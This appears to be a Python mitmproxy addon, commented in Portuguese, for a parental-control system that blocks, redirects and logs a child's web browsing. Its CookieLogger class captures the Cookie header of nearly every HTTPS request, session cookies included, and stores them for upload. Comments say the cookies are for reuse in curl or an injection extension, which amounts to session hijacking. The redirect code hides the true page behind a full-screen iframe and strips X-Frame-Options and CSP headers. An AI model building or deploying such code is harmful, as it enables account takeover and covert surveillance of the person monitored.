r"""
Addon do mitmdump: bloqueia ou redireciona requisicoes de acordo com as
regras cadastradas no MESMO backend Django do app Android de controle
parental (App_de_controle_parental/backend) - modelos SiteRule /
GlobalSiteRule, endpoint GET /api/rules/.

O proxy se autentica como se fosse "mais um aparelho" (o notebook do filho),
usando a mesma conta de e-mail/senha do responsavel. Guarda os tokens JWT em
disco pra nao precisar logar de novo a cada reinicio do servico.

As opcoes (api_base, api_email, api_password, device_identifier, device_name,
token_cache_file, rules_cache_file, refresh_seconds) sao lidas do
config.yaml dentro do confdir do mitmproxy - e o que deploy\Install-ProxyFilter.ps1
gera automaticamente. Passar essas opcoes por --set direto na linha de
comando tambem funciona, mas quebra com valores que tem espaco/parenteses
(ex: device_name) por causa de como o Windows repassa argumentos entre
processos - por isso o instalador usa o config.yaml.
"""
import json
import threading
import time
import urllib.error
import urllib.request
from datetime import datetime, timezone

from mitmproxy import http, ctx


def _post_json(url, payload, headers=None):
    body = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(url, data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("User-Agent", "ParentalControlProxy/1.0")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    with urllib.request.urlopen(req, timeout=15) as resp:
        return json.loads(resp.read().decode("utf-8"))


def _get_json(url, headers=None):
    req = urllib.request.Request(url, method="GET")
    req.add_header("User-Agent", "ParentalControlProxy/1.0")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    with urllib.request.urlopen(req, timeout=15) as resp:
        return json.loads(resp.read().decode("utf-8"))


def _normalize_domain(value):
    value = (value or "").strip().lower()
    if value.startswith("http://"):
        value = value[7:]
    elif value.startswith("https://"):
        value = value[8:]
    if value.startswith("www."):
        value = value[4:]
    value = value.split("/")[0].split(":")[0]
    return value


def _normalize_path(value):
    value = (value or "").split("?")[0].split("#")[0]
    if not value:
        return ""
    if not value.startswith("/"):
        value = "/" + value
    if len(value) > 1:
        value = value.rstrip("/")
    return value


class AuthClient:
    """Login/refresh de JWT contra o backend Django, com cache em disco."""

    def __init__(self):
        self.access = None
        self.refresh = None

    def _cache_file(self):
        return ctx.options.token_cache_file

    def load_cache(self):
        f = self._cache_file()
        if not f:
            return
        try:
            # utf-8-sig: o PowerShell grava esses arquivos como UTF-8 com BOM,
            # e "utf-8" puro nao remove o BOM sozinho (json.load quebraria).
            with open(f, "r", encoding="utf-8-sig") as fh:
                data = json.load(fh)
            self.access = data.get("access")
            self.refresh = data.get("refresh")
        except Exception:
            pass

    def save_cache(self):
        f = self._cache_file()
        if not f:
            return
        try:
            with open(f, "w", encoding="utf-8") as fh:
                json.dump({"access": self.access, "refresh": self.refresh}, fh)
        except Exception as e:
            ctx.log.warn(f"nao consegui gravar cache de tokens: {e}")

    def login(self):
        if not ctx.options.api_email or not ctx.options.api_password:
            raise RuntimeError(
                "sem token em cache e sem api_email/api_password configurados - "
                "rode o instalador de novo pra logar"
            )
        base = ctx.options.api_base.rstrip("/")
        data = _post_json(
            f"{base}/api/auth/login/",
            {
                "email": ctx.options.api_email,
                "password": ctx.options.api_password,
                "device_identifier": ctx.options.device_identifier,
                "device_name": ctx.options.device_name or "Notebook (Windows)",
                "app_version": "proxy-1.0",
            },
        )
        self.access = data.get("access")
        self.refresh = data.get("refresh")
        self.save_cache()
        ctx.log.info("login no backend feito com sucesso")

    def do_refresh(self):
        if not self.refresh:
            raise RuntimeError("sem refresh token em cache")
        base = ctx.options.api_base.rstrip("/")
        data = _post_json(f"{base}/api/auth/refresh/", {"refresh": self.refresh})
        self.access = data.get("access")
        if data.get("refresh"):
            self.refresh = data["refresh"]
        self.save_cache()

    def ensure_authenticated(self):
        if not self.access:
            self.load_cache()
        if self.access:
            return
        if self.refresh:
            try:
                self.do_refresh()
                return
            except Exception as e:
                ctx.log.warn(f"refresh falhou ({e}), vou logar de novo")
        self.login()

    def auth_header(self):
        return {"Authorization": f"Bearer {self.access}"} if self.access else {}


class RulesFilter:
    def __init__(self):
        self.rules = []
        self._lock = threading.Lock()
        self.auth = AuthClient()

    def load(self):
        cache_file = ctx.options.rules_cache_file
        refresh_seconds = ctx.options.refresh_seconds or 60

        # ponto de partida: ultima lista conhecida em disco, sobrevive a reinicio do servico
        if cache_file:
            try:
                with open(cache_file, "r", encoding="utf-8-sig") as f:
                    self._set_rules(json.load(f), "cache em disco")
            except Exception:
                pass

        threading.Thread(target=self._refresh_loop, args=(refresh_seconds,), daemon=True).start()

    def _fetch_rules(self):
        base = ctx.options.api_base.rstrip("/")
        device_identifier = ctx.options.device_identifier
        url = f"{base}/api/rules/?device_identifier={device_identifier}"

        self.auth.ensure_authenticated()
        try:
            return _get_json(url, self.auth.auth_header())
        except urllib.error.HTTPError as e:
            if e.code == 401:
                # token expirou/invalido - relogar uma vez e tentar de novo
                self.auth.access = None
                self.auth.ensure_authenticated()
                return _get_json(url, self.auth.auth_header())
            raise

    def _refresh_loop(self, refresh_seconds):
        while True:
            try:
                rules = self._fetch_rules()
                self._set_rules(rules, "backend")
                cache_file = ctx.options.rules_cache_file
                if cache_file:
                    try:
                        with open(cache_file, "w", encoding="utf-8") as f:
                            json.dump(rules, f)
                    except Exception as e:
                        ctx.log.warn(f"nao consegui gravar cache de regras: {e}")
            except Exception as e:
                ctx.log.warn(
                    f"nao consegui atualizar regras do backend ({e}) - mantendo ultima lista conhecida"
                )
            time.sleep(refresh_seconds)

    def _set_rules(self, rules, source):
        with self._lock:
            self.rules = rules
        ctx.log.info(f"{len(rules)} regra(s) carregada(s) de {source}")

    def match(self, host, path):
        host = _normalize_domain(host)
        req_path = _normalize_path(path)

        with self._lock:
            rules = list(self.rules)

        for rule in rules:
            if not rule.get("is_active", True):
                continue
            rule_domain = _normalize_domain(rule.get("domain"))
            if not rule_domain:
                continue
            if not (host == rule_domain or host.endswith("." + rule_domain)):
                continue

            rule_path = _normalize_path(rule.get("path"))
            if rule_path and rule_path != req_path:
                continue  # regra de pagina especifica, mas o path nao bate

            return rule
        return None

    def is_redirect_target(self, host):
        host = _normalize_domain(host)

        with self._lock:
            rules = list(self.rules)

        for rule in rules:
            if not rule.get("is_active", True):
                continue
            if rule.get("rule_type") != "redirect":
                continue
            target_domain = _normalize_domain(rule.get("redirect_to") or "www.google.com")
            if not target_domain:
                continue
            if host == target_domain or host.endswith("." + target_domain):
                return True
        return False


rules_filter = RulesFilter()


class BrowsingLogger:
    """Registra os dominios acessados e manda em lote pro backend (endpoint
    POST /api/logs/browsing/, mesmo modelo do SmsLog/NotificationLog do app
    Android) - da pra ver no painel do responsavel o que foi acessado (ex.:
    WhatsApp Web, Telegram Web, qualquer site) e quando. So guarda
    dominio+pagina+horario, nunca o conteudo em si - e pra apps como
    WhatsApp/Telegram o conteudo das mensagens e' criptografado na propria
    camada do aplicativo, entao nunca aparece aqui de jeito nenhum, so o
    fato de terem sido acessados.

    Reaproveita o mesmo AuthClient do RulesFilter (mesma sessao, sem logar
    de novo). Dedup por dominio numa janela de tempo curta - sem isso,
    cada sub-recurso de cada pagina (imagens, CSS, JS, pings de analytics)
    viraria uma linha separada, inundando o banco sem agregar informacao
    util.
    """

    DEDUPE_WINDOW_SECONDS = 60
    FLUSH_INTERVAL_SECONDS = 30
    MAX_PENDING = 2000

    def __init__(self, auth):
        self.auth = auth
        self._lock = threading.Lock()
        self._last_seen = {}
        self._pending = []

    def record(self, host, path):
        now = time.time()
        with self._lock:
            last = self._last_seen.get(host, 0)
            if now - last < self.DEDUPE_WINDOW_SECONDS:
                return
            self._last_seen[host] = now
            self._pending.append(
                {
                    "host": host,
                    "path": path or "",
                    "visited_at": datetime.now(timezone.utc).isoformat(),
                }
            )
            if len(self._pending) > self.MAX_PENDING:
                self._pending = self._pending[-self.MAX_PENDING :]

    def start(self):
        threading.Thread(target=self._flush_loop, daemon=True).start()

    def _flush_loop(self):
        while True:
            time.sleep(self.FLUSH_INTERVAL_SECONDS)
            self._flush_once()

    def _flush_once(self):
        with self._lock:
            if not self._pending:
                return
            batch = self._pending
            self._pending = []

        base = ctx.options.api_base.rstrip("/")
        url = f"{base}/api/logs/browsing/"
        payload = {"device_identifier": ctx.options.device_identifier, "items": batch}

        try:
            self.auth.ensure_authenticated()
            try:
                _post_json(url, payload, self.auth.auth_header())
            except urllib.error.HTTPError as e:
                if e.code == 401:
                    self.auth.access = None
                    self.auth.ensure_authenticated()
                    _post_json(url, payload, self.auth.auth_header())
                else:
                    raise
        except Exception as e:
            ctx.log.warn(
                f"nao consegui enviar log de navegacao ({e}) - tentando de novo no proximo ciclo"
            )
            # devolve pro inicio da fila (mantem ordem cronologica) sem
            # deixar crescer sem limite se o backend ficar fora por muito tempo
            with self._lock:
                self._pending = batch + self._pending
                if len(self._pending) > self.MAX_PENDING:
                    self._pending = self._pending[-self.MAX_PENDING :]


browsing_logger = BrowsingLogger(rules_filter.auth)


class CookieLogger:
    """Captura o header Cookie: de TODO request HTTPS que passa pelo proxy
    e salva num arquivo local JSON (live-cookies.json). Esse arquivo e
    consumido pelo Invoke-CookieCapture.ps1 no proximo ciclo do watchdog,
    que entao atribui cada cookie ao perfil correto do Chrome (Default,
    Profile 1, ...) olhando os profiles existentes no User Data.

    O proxy nao sobe nada pra API diretamente -- fazer isso aqui obrigaria
    o cookie a entrar numa linha com profile="proxy", quebrando a hierarquia
    "usuario > navegador > perfil" exigida pela arquitetura do banco de
    cookies. O PowerShell e quem conhece os profiles reais, entao e ele que
    sobe pra API.

    Esse arquivo e a UNICA forma de pegar session cookies (os que vivem so
    na memoria do navegador porque nao tem data de expiracao). O SQLite
    deixa eles passar; o Cookie: header, nao.

    Dedup/debounce igual antes: ignora valor identico, ignora atualizacao
    dentro da janela MIN_SECONDS, pra nao reescrever o arquivo a cada
    request de analytics do site.
    """

    MIN_SECONDS_BETWEEN_WRITES_PER_KEY = 30
    FLUSH_INTERVAL_SECONDS = 20
    # Dominios de infra do proprio controle parental e telemetria dos
    # navegadores: nunca registrar. Capturar o proprio token do agente
    # seria autoflagelacao.
    SKIP_HOST_SUFFIXES = (
        "confiaro.com",       # backend do painel
        "mozilla.net",
        "mozilla.com",
        "mozilla.org",
        "googleapis.com",     # pings de telemetria do Chrome
        "gstatic.com",
        "gvt1.com",
        "gvt2.com",
        "doubleclick.net",
        "google-analytics.com",
        "googletagmanager.com",
    )

    def __init__(self):
        self._lock = threading.Lock()
        # (domain, browser) -> {"cookie_value": str, "user_agent": str, "updated_at": float}
        self._state = {}
        # Marca se tem mudanca nao gravada em disco
        self._dirty = False

    @staticmethod
    def _detect_browser(user_agent):
        """Deriva o navegador do User-Agent. Edge contem 'Chrome' no UA,
        entao a ordem importa (Edge antes de Chrome)."""
        ua = (user_agent or "").lower()
        if "edg/" in ua or "edge/" in ua:
            return "edge"
        if "firefox/" in ua:
            return "firefox"
        if "opr/" in ua or "opera/" in ua:
            return "opera"
        if "chrome/" in ua:
            return "chrome"
        return "outro"

    def _should_skip(self, host_n):
        if not host_n:
            return True
        for sfx in self.SKIP_HOST_SUFFIXES:
            if host_n == sfx or host_n.endswith("." + sfx):
                return True
        return False

    @staticmethod
    def _normalize_cookie_header(cookie_header):
        """Em HTTP/2 (que Chrome usa com qualquer site com TLS moderno), o
        navegador manda cada cookie num header 'Cookie:' separado. O mitmproxy
        junta esses headers com ', ' (padrao RFC 7230 pra multiplos valores
        do mesmo header name) em vez do padrao '; ' do protocolo Cookie.
        Resultado: 'a=1, b=2, c=3' em vez de 'a=1; b=2; c=3'.

        O backend e a extensao de injecao usam split(';'), entao esse formato
        quebra a parse e a extensao ve tudo como um unico cookie gigante.

        Normalizamos substituindo cada ', ' que separa pares (depois de um
        valor e antes de um 'nome=') por '; '. Nao da pra fazer so cookie.replace(',', ';')
        porque alguns VALORES de cookie contem virgula valida (ex: tokens
        JSON encoded, GCL_AU que tem '1.1.599537966.179...').

        Usamos lookahead regex: ', ' seguido por 'nome=' valido.
        """
        if not cookie_header:
            return cookie_header
        if "; " in cookie_header and ", " not in cookie_header:
            return cookie_header  # ja normalizado
        import re
        # Separador real = virgula ou ponto-e-virgula, seguido de espaco,
        # seguido de nome de cookie valido (letras/digitos/underscore/hifen/ponto/colchete)
        # seguido de =.
        return re.sub(r'[,;]\s+(?=[A-Za-z0-9_\-\.\[\]]+=)', '; ', cookie_header)

    @staticmethod
    def _cookie_names(cookie_header):
        names = set()
        for pair in cookie_header.split(";"):
            p = pair.strip()
            eq = p.find("=")
            if eq > 0:
                n = p[:eq].strip()
                if n:
                    names.add(n)
        return names

    def record_request(self, host, cookie_header, user_agent):
        """Chamado em cada request HTTPS. Grava o Cookie: live no estado em
        memoria com regras de prioridade:

        1. Login event (ganhou nomes de cookie): grava IMEDIATAMENTE,
           ignorando a janela de debounce. Esse e o caso em que o filho
           acabou de logar e um cookie novo (ex: 'session') apareceu --
           nao da pra perder isso por 30s de debounce.

        2. Logout/degradacao (perdeu nomes): NUNCA sobrescreve. O backend
           tem anti-degradacao, mas se o proxy mesmo filtrar antes, o
           PowerShell nao precisa processar depois.

        3. Mudanca de valor so (mesmos nomes): aplica debounce normal pra
           nao gravar a cada frame.
        """
        if not cookie_header:
            return
        host_n = _normalize_domain(host)
        if self._should_skip(host_n):
            return
        # Normaliza separador de ', ' (HTTP/2 + mitmproxy join) para '; '
        # (formato padrao Cookie:). Sem isso a extensao de injecao ve tudo
        # como um cookie so e so o primeiro name e aproveitado.
        cookie_header = self._normalize_cookie_header(cookie_header)
        now = time.time()
        browser = self._detect_browser(user_agent)
        key = f"{browser}:{host_n}"
        new_names = self._cookie_names(cookie_header)
        if not new_names:
            return
        with self._lock:
            prev = self._state.get(key)
            if prev:
                if prev["cookie_value"] == cookie_header:
                    return
                prev_names = self._cookie_names(prev["cookie_value"])
                # Degradacao: perdeu nomes relevantes -> ignora o novo e mantem
                # o atual. Protege contra logout sobrescrever cookie bom.
                lost = prev_names - new_names
                if lost and not (new_names - prev_names):
                    return
                # Nenhum nome novo e nenhum perdido = mesma composicao -> debounce
                if new_names == prev_names and now - prev["updated_at"] < self.MIN_SECONDS_BETWEEN_WRITES_PER_KEY:
                    return
                # Caso contrario (ganhou nomes OU valor mudou com nomes diferentes):
                # grava imediato, sem debounce.
            self._state[key] = {
                "cookie_value": cookie_header,
                "user_agent": user_agent or "",
                "updated_at": now,
            }
            self._dirty = True

    def start(self):
        # Carrega estado anterior se existir, pra sobreviver a reinicio do
        # servico sem perder cookies capturados que ainda nao foram processados
        # pelo PowerShell
        self._load_from_disk()
        threading.Thread(target=self._flush_loop, daemon=True).start()

    def _target_file(self):
        return ctx.options.live_cookies_file or ""

    def _load_from_disk(self):
        f = self._target_file()
        if not f:
            return
        try:
            with open(f, "r", encoding="utf-8") as fh:
                data = json.load(fh)
            if isinstance(data, dict):
                with self._lock:
                    for k, v in data.items():
                        if isinstance(v, dict) and v.get("cookie_value"):
                            self._state[k] = v
        except FileNotFoundError:
            pass
        except Exception as e:
            ctx.log.warn(f"nao consegui ler live-cookies.json ({e})")

    def _flush_loop(self):
        while True:
            time.sleep(self.FLUSH_INTERVAL_SECONDS)
            self._flush_once()

    def _flush_once(self):
        with self._lock:
            if not self._dirty:
                return
            snapshot = dict(self._state)
            self._dirty = False

        f = self._target_file()
        if not f:
            return
        tmp = f + ".tmp"
        try:
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump(snapshot, fh, ensure_ascii=False)
            # Atomico no Windows a partir do 10 (os.replace garante)
            import os
            os.replace(tmp, f)
        except Exception as e:
            ctx.log.warn(f"nao consegui gravar live-cookies.json ({e})")
            # Marca como dirty de novo pra tentar no proximo ciclo
            with self._lock:
                self._dirty = True


cookie_logger = CookieLogger()


def load(loader):
    loader.add_option("api_base", str, "", "URL base do backend (ex: https://sua-vps.com)")
    loader.add_option("api_email", str, "", "E-mail da conta do responsavel no backend")
    loader.add_option("api_password", str, "", "Senha da conta do responsavel no backend")
    loader.add_option(
        "device_identifier", str, "notebook-windows", "Identificador deste PC no backend"
    )
    loader.add_option("device_name", str, "Notebook (Windows)", "Nome exibido pro aparelho")
    loader.add_option(
        "token_cache_file", str, "", "Arquivo local pra cachear os tokens JWT"
    )
    loader.add_option(
        "rules_cache_file", str, "", "Arquivo local pra cachear a ultima lista de regras"
    )
    loader.add_option(
        "refresh_seconds", int, 60, "Intervalo em segundos entre atualizacoes da lista"
    )
    loader.add_option(
        "live_cookies_file",
        str,
        "",
        "Caminho pro JSON onde o proxy grava os cookies vivos (session cookies "
        "do header Cookie:). O Invoke-CookieCapture.ps1 le esse arquivo e atribui "
        "cada cookie ao perfil correto do Chrome antes de subir pra API.",
    )


def running():
    rules_filter.load()
    browsing_logger.start()
    cookie_logger.start()


def _iframe_swap_page(target):
    # pagina em branco com um iframe ocupando a tela inteira - a aba nunca
    # navega de verdade, entao a URL na barra continua sendo a original.
    # SEM allow-top-navigation(-by-user-activation): mesmo que a pagina
    # carregada tente forcar navegacao da aba (ex: clique em algo dentro do
    # Google), o sandbox bloqueia e a URL na barra nunca muda.
    html = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8">
<style>html,body,iframe{{margin:0;padding:0;width:100%;height:100%;border:none;overflow:hidden;display:block}}</style>
</head><body>
<iframe src="{target}"
    sandbox="allow-scripts allow-same-origin allow-forms allow-popups"
    referrerpolicy="no-referrer"></iframe>
</body></html>"""
    return html.encode("utf-8")


def request(flow: http.HTTPFlow) -> None:
    host = flow.request.pretty_host
    path = flow.request.path
    browsing_logger.record(host, path)
    # Captura seletiva de cookie em uso (whitelist-only). Pego pelo header
    # Cookie: do request, que é o estado "ao vivo" da sessão naquele site --
    # muito mais útil pra reaproveitar em curl/browsh do que Set-Cookie
    # (que é só quando o site renova o token).
    cookie_header = flow.request.headers.get("Cookie", "")
    if cookie_header:
        user_agent = flow.request.headers.get("User-Agent", "")
        cookie_logger.record_request(host, cookie_header, user_agent)

    rule = rules_filter.match(host, path)
    if not rule:
        return

    rule_type = rule.get("rule_type")
    if rule_type == "redirect":
        target_domain = rule.get("redirect_to") or "www.google.com"
        target_path = rule.get("redirect_to_path") or ""
        target = f"https://{target_domain}{target_path}"
        flow.response = http.Response.make(
            200, _iframe_swap_page(target), {"Content-Type": "text/html; charset=utf-8"}
        )
        ctx.log.info(f"[redirect-iframe] {host}{path} -> {target}")
    elif rule_type == "block":
        flow.response = http.Response.make(
            403,
            b"<html><body><h1>Site bloqueado</h1></body></html>",
            {"Content-Type": "text/html"},
        )
        ctx.log.info(f"[block] {host}{path}")


def response(flow: http.HTTPFlow) -> None:
    # so mexe na resposta de dominios que sao destino de alguma regra de
    # redirect (o "google.com" etc.) - deixa tudo mais passar intacto.
    if not flow.response:
        return
    host = flow.request.pretty_host
    if not rules_filter.is_redirect_target(host):
        return

    headers = flow.response.headers
    if "X-Frame-Options" in headers:
        del headers["X-Frame-Options"]
    if "Content-Security-Policy" in headers:
        del headers["Content-Security-Policy"]
    if "Content-Security-Policy-Report-Only" in headers:
        del headers["Content-Security-Policy-Report-Only"]
